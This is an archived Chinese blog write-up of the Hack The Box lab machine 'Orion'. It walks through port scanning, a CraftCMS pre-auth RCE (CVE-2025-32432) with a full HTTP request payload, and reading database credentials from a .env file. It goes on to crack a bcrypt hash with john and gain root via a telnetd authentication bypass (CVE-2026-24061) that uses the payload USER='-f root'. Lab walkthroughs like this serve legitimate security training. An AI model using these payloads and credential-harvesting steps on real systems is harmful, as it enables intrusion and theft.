---
title: HTB Orion
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/10/09/htb-orion
published_at: '2026-10-09'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Orion About Orion is a very easy Lin…
license: 版权归原作者所有
content_hash: sha256:ad25829d565ea49e2f8a0e3226d52709351a00310c45c426b25db4803816314a
---

> **原文标题**：HTB Orion
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/10/09/htb-orion>
> **发布日期**：2026-10-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年10月9日2026年10月9日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB **Orion**

#### About

`Orion` is a very easy Linux machine that features CSRF Validation Bypass and exploration of CraftCMS and Telnetd. The foothold includes achieving remote code execution by exploiting CVE-2025-32432 in a vulnerable version of CraftCMS. Then the default Craft environment variable file exposes the credentials for its MySQL database, which contains a crackable password. The password has been reused and leads to SSH access to the user on the machine. Finally, privilege escalation is achieved by finding and exploiting a vulnerable version of telnetd (CVE-2026-24061), allowing authentication bypass to root.

## 信息收集

tcp端口扫描：

```bash
sudo nmap --min-rate 10000 -p- -Pn 10.129.67.19
└─$ sudo nmap --min-rate 10000 -p- -Pn 10.129.67.19
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-06 23:01 -0400
Nmap scan report for 10.129.67.19
Host is up (0.48s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 12.72 seconds
```

常见端口，进行详细信息扫描：

```bash
sudo nmap -sT -sC -sV -O -p22,80,8080 10.129.67.19
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sV -sC -O -p22,80,8080 -Pn 10.129.67.19
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-06 23:05 -0400
Stats: 0:00:28 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 93.75% done; ETC: 23:06 (0:00:00 remaining)
Stats: 0:00:28 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 93.75% done; ETC: 23:06 (0:00:00 remaining)
Nmap scan report for 10.129.67.19
Host is up (0.48s latency).

PORT     STATE  SERVICE    VERSION
22/tcp   open   ssh        OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp   open   http       nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://orion.htb/
8080/tcp closed http-proxy
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 30.01 seconds
```

http://orion.htb/

在/etc/hosts里面添加一下记录:

```bash
sudo nano /etc/hosts
```

linux机器，Ubutun。只有80端口是最值得看的。

UDP扫描：

```bash
sudo namp -sU --top-ports 100 -Pn 10.129.67.19

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 -Pn 10.129.67.19
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-06 23:06 -0400
Nmap scan report for 10.129.67.19
Host is up (0.25s latency).
Not shown: 95 closed udp ports (port-unreach)
PORT      STATE         SERVICE
68/udp    open|filtered dhcpc
1027/udp  open|filtered unknown
9200/udp  open|filtered wap-wsp
49154/udp open|filtered unknown
49188/udp open|filtered unknown

Nmap done: 1 IP address (1 host up) scanned in 96.31 seconds
```

似乎是误报，因为都被防护墙防护住了。

漏洞脚本扫描应该扫描不到东西，但不过也可以尝试一下：

```bash
sudo nmap --script=vuln -p22,80 -Pn 10.129.67.19
```

## web渗透

去80端口搂一眼：

![image-20261007111406980](./images/02.webp)

![image-20261007111425571](./images/03.webp)

Powered by CraftCMS

提交了一下邮箱之类的信息，抓包发现这个网站是存在/api这个路由的：

![image-20261007112022240](./images/04.webp)

先去了解一下CraftCMS

这个cms内容管理系统和wordpress差不多，甚至有人说这是wordpress的代替品。开源的CMS，意味着是可以找到目录的。

上目录扫描：

```bash
sudo gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://orion.htb -t 64 --no-error
```

![image-20261007130948435](./images/05.webp)

我们查看有没有子域名：

/admin

![image-20261007130705620](./images/06.webp)

发现版本CMS是5.6.16

尝试弱密码不成功，搜索一下CVE或者公开利用：

https://chinese.opswat.com/blog/cve-2025-32432-unauthenticated-remote-code-execution-in-craft-cms

CVE-2025-32432 影响 Craft CMS 3.0.0-RC1 至 3.9.14、4.0.0-RC1 至 4.14.14 以及 5.0.0-RC1 至 5.6.16 版本。 该漏洞被归类为CWE-94：代码注入，源于对不可信输入的不当处理，最终导致未经身份验证的远程代码执行（RCE）。

```bash
CraftSessionId=lvjkaovd34gd3c6kc3ubcek8du

Set-Cookie: CRAFT_CSRF_TOKEN=cfd0bf35a2a0d4dcc7e122906ce08e6a7e97f4a68a419f32e083e79f89002d8ba%3A2%3A%7Bi%3A0%3Bs%3A16%3A%22CRAFT_CSRF_TOKEN%22%3Bi%3A1%3Bs%3A40%3A%22we0ygKpCfqAYCq_kJ1KOzIIlEettr0WXBMpLVJlZ%22%3B%7D

"csrfTokenValue":"NKGm1UgP7b_1Kv8qYiXqb6kW2C4PB7RaZ7CPEWb6igaUQLxtGU24bUPElqwvRJ38k1u-cyFUtQTjJ5NhdU79NiLV-2UUyt1e1g3MIU8H1Dc="

POST /index.php?p=actions/assets/generate-transform&cmd=cat+/flag HTTP/1.1
Host: *
User-Agent: python-requests/2.31.0
Accept-Encoding: gzip, deflate, br
Accept: */*
Connection: keep-alive
X-CSRF-Token: GM1az2vUuafaLj6-e1vNwnf3J1o3PNO4PzXFGsaz5fpdGuXNQmURpHqMF5pS5f2Unh1J-hBru_Umo1cARWi1-gpXrUOR8b-yLjfIlDdXaZ0=
Cookie: CRAFT_CSRF_TOKEN=ce2a38cdca05ac9b1d525070d2e97ade9e46a2f16ac729a10fa474e24ee92271a%3A2%3A%7Bi%3A0%3Bs%3A16%3A%22CRAFT_CSRF_TOKEN%22%3Bi%3A1%3Bs%3A40%3A%22bAMU91D3D3wDk0v7QTpZrTfB5bhYWBZHs--Yu2x9%22%3B%7D;CraftSessionId=d6fc4482987fd74fe1a9ddcf6cab7d40
Content-Length: 229
Content-Type: application/json

{"assetId": 0, "handle": {"width": 1, "height": 1, "as hack": {"class": "craft\\behaviors\\FieldLayoutBehavior", "__class": "yii\\rbac\\PhpManager", "__construct()": [{"itemFile": "/tmp/sess_d6fc4482987fd74fe1a9ddcf6cab7d40"}]}}}
```

至此searchsploit的py文件打不通，msf的：

```bash
msf > search exploit CVE-2025-32432

Matching Modules
================

   #  Name                                                    Disclosure Date  Rank       Check  Description
   -  ----                                                    ---------------  ----       -----  -----------
   0  exploit/linux/http/craftcms_preauth_rce_cve_2025_32432  2025-04-14       excellent  Yes    Craft CMS Image Transform Preauth RCE (CVE-2025-32432)
   1    \_ target: PHP In-Memory                              .                .          .      .
   2    \_ target: Unix/Linux Command Shell                   .                .          .      .

Interact with a module by name or index. For example info 2, use 2 or use exploit/linux/http/craftcms_preauth_rce_cve_2025_32432
After interacting with a module you can manually set a TARGET with set TARGET 'Unix/Linux Command Shell'
```

![image-20261008095416184](./images/07.webp)

![image-20261008095533511](./images/08.webp)

提升交互性可以用：

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

![image-20261008095701826](./images/09.webp)

家目录下有adam用户

进入上级目录，发现了.env

![image-20261008095855110](./images/10.webp)

```bash
www-data@orion:~/html/craft$ cat .env
# Read about configuration, here:
# https://craftcms.com/docs/5.x/configure.html

# The application ID used to to uniquely store session and cache data, mutex locks, and more
CRAFT_APP_ID=CraftCMS--67912ad2-1f1b-4993-bfec-e64daa5c23ff

# The environment Craft is currently running in (dev, staging, production, etc.)
CRAFT_ENVIRONMENT=dev

# General settings
CRAFT_SECURITY_KEY=RRS86F6i2JQKdC6kfEI7frVxA47WVMx8
CRAFT_DEV_MODE=true
CRAFT_ALLOW_ADMIN_CHANGES=true
CRAFT_DISALLOW_ROBOTS=true
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=orion
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
CRAFT_DB_SCHEMA=
CRAFT_DB_TABLE_PREFIX=

PRIMARY_SITE_URL=http://orion.htb/
```

我们得知了数据库密码，但不过一般不允许我们登陆的。

![image-20261008100031524](./images/11.webp)

搂一眼在内网开放的tcp:

![image-20261008101254908](./images/12.webp)

| **tcp** | `127.0.0.53:53` | **systemd-resolved** (本地 DNS 存根解析器) | 正常系统组件，通常无需关注。 |
| --- | --- | --- | --- |
| **tcp** | `127.0.0.1:23` | **Telnet** | **值得注意！** Telnet 是明文协议，通常不应开放。如果它只绑定在 `127.0.0.1`，可能是某个内部调试服务、Honeypot（蜜罐），或者是通过 SSH 端口转发暴露出来的内部服务。 |
| **tcp** | `0.0.0.0:22` | **OpenSSH Server** | 正常的 SSH 远程管理服务，对外全网开放。 |
| **tcp** | `0.0.0.0:80` | **Nginx / Apache / HTTP 服务** | Web 服务器，对外全网开放。这是你之前运行 Gobuster 和漏洞脚本的目标。 |
| **tcp** | `127.0.0.1:3306` | **MySQL / MariaDB** | 数据库服务。绑定在 `127.0.0.1` 意味着它**拒绝外部直接连接**，只能通过本地（或 SSH 隧道/端口转发）访问。 |
| **udp** | `0.0.0.0:68` | **DHCP Client** (dhclient) | 正常系统组件，用于从路由器获取 IP 地址。 |

查看Telnet:

```bash
www-data@orion:~/html/craft$ find / -name telnetd 2>/dev/null
/usr/local/sbin/telnetd
/usr/libexec/telnetd
www-data@orion:~/html/craft$
```

没有入手点了，使用Linpeas

![image-20261008145755050](./images/13.webp)

这一串都是能打的？

CVE-2026-43499是安卓的。

![image-20261008150336441](./images/14.webp)

剩下的CVE都没有办法提前。

登录mysql吧：

```bash
mysql -h 127.0.0.1 -P 3306 -u root -p
```

一开始的时候应该是命令出现偏差导致无法登录mssql。

查询数据库

```bash
MariaDB [(none)]> SHOW DATABASES;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| orion              |
| performance_schema |
| sys                |
+--------------------+
5 rows in set (0.004 sec)
```

```bash
MariaDB [(none)]> USE orion;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [orion]> SHOW TABLES;
+----------------------------+
| Tables_in_orion            |
+----------------------------+
| addresses                  |
| announcements              |
| assetindexdata             |
| assetindexingsessions      |
| assets                     |
| assets_sites               |
| authenticator              |
| categories                 |
| categorygroups             |
| categorygroups_sites       |
| changedattributes          |
| changedfields              |
| craftidtokens              |
| deprecationerrors          |
| drafts                     |
| elementactivity            |
| elements                   |
| elements_bulkops           |
| elements_owners            |
| elements_sites             |
| entries                    |
| entries_authors            |
| entrytypes                 |
| fieldlayouts               |
| fields                     |
| globalsets                 |
| gqlschemas                 |
| gqltokens                  |
| imagetransformindex        |
| imagetransforms            |
| info                       |
| migrations                 |
| plugins                    |
| projectconfig              |
| queue                      |
| recoverycodes              |
| relations                  |
| resourcepaths              |
| revisions                  |
| searchindex                |
| sections                   |
| sections_entrytypes        |
| sections_sites             |
| sequences                  |
| sessions                   |
| shunnedmessages            |
| sitegroups                 |
| sites                      |
| sso_identities             |
| structureelements          |
| structures                 |
| systemmessages             |
| taggroups                  |
| tags                       |
| tokens                     |
| usergroups                 |
| usergroups_users           |
| userpermissions            |
| userpermissions_usergroups |
| userpermissions_users      |
| userpreferences            |
| users                      |
| volumefolders              |
| volumes                    |
| webauthn                   |
| widgets                    |
+----------------------------+
66 rows in set (0.001 sec)
```

```bash
MariaDB [orion]> DESCRIBE users;
+----------------------------+---------------------+------+-----+---------+-------+
| Field                      | Type                | Null | Key | Default | Extra |
+----------------------------+---------------------+------+-----+---------+-------+
| id                         | int(11)             | NO   | PRI | NULL    |       |
| photoId                    | int(11)             | YES  | MUL | NULL    |       |
| affiliatedSiteId           | int(11)             | YES  | MUL | NULL    |       |
| active                     | tinyint(1)          | NO   | MUL | 0       |       |
| pending                    | tinyint(1)          | NO   | MUL | 0       |       |
| locked                     | tinyint(1)          | NO   | MUL | 0       |       |
| suspended                  | tinyint(1)          | NO   | MUL | 0       |       |
| admin                      | tinyint(1)          | NO   |     | 0       |       |
| username                   | varchar(255)        | YES  | MUL | NULL    |       |
| fullName                   | varchar(255)        | YES  |     | NULL    |       |
| firstName                  | varchar(255)        | YES  |     | NULL    |       |
| lastName                   | varchar(255)        | YES  |     | NULL    |       |
| email                      | varchar(255)        | YES  | MUL | NULL    |       |
| password                   | varchar(255)        | YES  |     | NULL    |       |
| lastLoginDate              | datetime            | YES  |     | NULL    |       |
| lastLoginAttemptIp         | varchar(45)         | YES  |     | NULL    |       |
| invalidLoginWindowStart    | datetime            | YES  |     | NULL    |       |
| invalidLoginCount          | tinyint(3) unsigned | YES  |     | NULL    |       |
| lastInvalidLoginDate       | datetime            | YES  |     | NULL    |       |
| lockoutDate                | datetime            | YES  |     | NULL    |       |
| hasDashboard               | tinyint(1)          | NO   |     | 0       |       |
| verificationCode           | varchar(255)        | YES  | MUL | NULL    |       |
| verificationCodeIssuedDate | datetime            | YES  |     | NULL    |       |
| unverifiedEmail            | varchar(255)        | YES  |     | NULL    |       |
| passwordResetRequired      | tinyint(1)          | NO   |     | 0       |       |
| lastPasswordChangeDate     | datetime            | YES  |     | NULL    |       |
| dateCreated                | datetime            | NO   |     | NULL    |       |
| dateUpdated                | datetime            | NO   |     | NULL    |       |
+----------------------------+---------------------+------+-----+---------+-------+
28 rows in set (0.002 sec)
```

查询admin：

```bash
MariaDB [orion]> SELECT id, username, password FROM users;
+----+----------+--------------------------------------------------------------+
| id | username | password                                                     |
+----+----------+--------------------------------------------------------------+
|  1 | admin    | $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS |
+----+----------+--------------------------------------------------------------+
1 row in set (0.001 sec)
```

## 立足点

破解一下：

```bash
hashid -m "$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS"
┌──(kali㉿kali)-[~/Desktop]
└─$ hashid -m '$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS'
Analyzing '$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS'
[+] Blowfish(OpenBSD) [Hashcat Mode: 3200]
[+] Woltlab Burning Board 4.x
[+] bcrypt [Hashcat Mode: 3200]
```

当然可以用hashcat：

```bash
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
```

但不过我的虚拟机找不到显卡，所以直接用john：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ john hash.txt --wordlist /usr/share/wordlists/rockyou.txt
```

![image-20261009094222155](./images/15.webp)

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ john hash.txt --show
?:darkangel

1 password hash cracked, 0 left
```

拿去登录

![image-20261009094309522](./images/16.webp)

yes!!!

```bash
[sudo] password for adam:
Sorry, user adam may not run sudo on orion.
```

没有sudo 。

## 提权root

也没有特权文件

![image-20261009094809351](./images/17.webp)

```bash
m@orion:~$ netstat -tuln
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN
tcp        0      0 127.0.0.1:23            0.0.0.0:*               LISTEN
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN
tcp6       0      0 :::22                   :::*                    LISTEN
udp        0      0 127.0.0.53:53           0.0.0.0:*
udp        0      0 0.0.0.0:68              0.0.0.0:*
```

内网的开放端口

![image-20261009095145482](./images/18.webp)

```bash
adam@orion:~$ find / -name telneted 2>/dev/null
adam@orion:~$ find / -name telnetd 2>/dev/null
/usr/local/sbin/telnetd
/usr/libexec/telnetd
```

![image-20261009095609001](./images/19.webp)

telnetd (GNU inetutils) 2.7

CVE-2026-24061

[sh4den/CVE-2026-24061: Proof of Concept: CVE-2026-24061 is a critical authentication bypass vulnerability in GNU inetutils-telnetd allowing unauthenticated remote attackers to gain instant root shell access via malicious NEW_ENVIRON telnet option exploitation.](https://github.com/sh4den/CVE-2026-24061)

```bash
adam@orion:~$ echo "cat /root/root.txt" | python3 main.py -u 127.0.0.1

    ╔═══════════════════════════════════════════════════════════════╗
    ║     CVE-2026-24061 - GNU inetutils-telnetd Auth Bypass        ║
    ║                                                               ║
    ║  CVSS Score: 9.8 (Critical)                                   ║
    ║  Impact: Remote Authentication Bypass - Instant Root Shell    ║
    ║                                                               ║
    ║          This tool is part of the HGrab Framework.            ║
    ╚═══════════════════════════════════════════════════════════════╝

[2026-10-09 02:04:56] [INFO] Target: 127.0.0.1:23, User: root
[2026-10-09 02:04:56] [SUCCESS] Connected to 127.0.0.1:23
[2026-10-09 02:04:56] [INFO] Reading commands from stdin
[2026-10-09 02:04:56] [EXPLOIT] Sent payload: USER='-f root'

Linux 5.15.0-177-generic (orion) (pts/2)

cat /root/root.txt
exit
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-177-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Fri Oct  9 02:04:56 AM UTC 2026

  System load:  0.0               Processes:             232
  Usage of /:   79.8% of 5.81GB   Users logged in:       1
  Memory usage: 15%               IPv4 address for eth0: 10.129.244.146
  Swap usage:   0%

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

2 additional security updates can be applied with ESM Apps.
Learn more about enabling ESM Apps service at https://ubuntu.com/esm

The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Last login: Fri Oct  9 02:03:43 UTC 2026 from localhost on pts/2
root@orion:~# cat /root/root.txt
d408902bef769501cdae55e79a9babfd
root@orion:~# exit
logout
```

![image-20261009100705429](./images/20.webp)

直接运行就是root。

## 总结

考察hashcat的使用，john，hashid工具，nmap的使用，bp抓包，gobuster目录爆破，目录爆破这一块。数据库语句查询，msf框架的使用。

![image-20261009100832931](./images/21.webp)

[HTB Orion](https://grrchmy.cn/2026/10/09/htb-orion/)
<https://grrchmy.cn/2026/10/09/htb-orion/>

作者
:   清屿

发布于
:   2026年10月9日

更新于
:   2026年10月9日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
